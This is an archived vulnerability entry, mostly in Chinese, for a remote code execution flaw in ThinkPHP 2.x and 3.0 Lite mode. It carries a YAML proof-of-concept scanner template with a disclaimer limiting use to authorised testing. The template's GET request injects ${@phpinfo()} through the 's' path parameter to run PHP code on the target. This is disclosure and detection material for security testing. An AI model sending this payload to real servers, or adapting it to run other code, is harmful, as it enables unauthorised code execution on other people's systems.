---
title: 'thinkphp-2-rce: ThinkPHP 2 3 ''s'' Parameter RCE'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ThinkPHP 2
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/thinkphp-2-rce.yaml
biupoc_url: https://poc.biu.life/ti/8lt8sr6c2qId2eD7xbY-GKZ3oX7OpNOB8PS7CERYzw7UFtxQa8EHAMgIcoVaN22yOScq5XZkIuvMVY0GRjanBGSJ1w
references:
- https://github.com/vulhub/vulhub/blob/master/thinkphp/2-rce/README.md
- https://docs.escape.tech/documentation/reference/vulnerabilities/thinkphp_2_rce/
- https://pentest-tools.com/vulnerabilities-exploits/thinkphp-2-3-remote-code-execution_25846
- https://github.com/vulhub/vulhub/tree/master/thinkphp/2-rce
---

# thinkphp-2-rce: ThinkPHP 2 3 's' Parameter RCE

> 数据来源：[BiuPoC](https://poc.biu.life/ti/8lt8sr6c2qId2eD7xbY-GKZ3oX7OpNOB8PS7CERYzw7UFtxQa8EHAMgIcoVaN22yOScq5XZkIuvMVY0GRjanBGSJ1w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ThinkPHP 2
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ThinkPHP 2.x version and 3.0 in Lite mode Remote Code Execution.

## PoC

```yaml
id: thinkphp-2-rce

info:
  name: ThinkPHP 2 3 's' Parameter RCE
  author: dr_set
  severity: critical
  description: ThinkPHP 2.x version and 3.0 in Lite mode Remote Code Execution.
  reference:
    - https://github.com/vulhub/vulhub/tree/0a0bc719f9a9ad5b27854e92bc4dfa17deea25b4/thinkphp/2-rce

rules:
  r0:
    request:
      method: GET
      path: /index.php?s=/index/index/name/$%7B@phpinfo()%7D
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'PHP Extension') && 
      response.body.bcontains(b'PHP Version') && 
      response.body.bcontains(b'ThinkPHP')
expression: r0()
```

独立文件：[`pocs/2025/2025_thinkphp-2-rce-thinkphp-2-3-s-parameter-rce.yaml`](../../pocs/2025/2025_thinkphp-2-rce-thinkphp-2-3-s-parameter-rce.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/thinkphp-2-rce.yaml
- https://github.com/vulhub/vulhub/blob/master/thinkphp/2-rce/README.md
- https://docs.escape.tech/documentation/reference/vulnerabilities/thinkphp_2_rce/
- https://pentest-tools.com/vulnerabilities-exploits/thinkphp-2-3-remote-code-execution_25846
- https://github.com/vulhub/vulhub/tree/master/thinkphp/2-rce
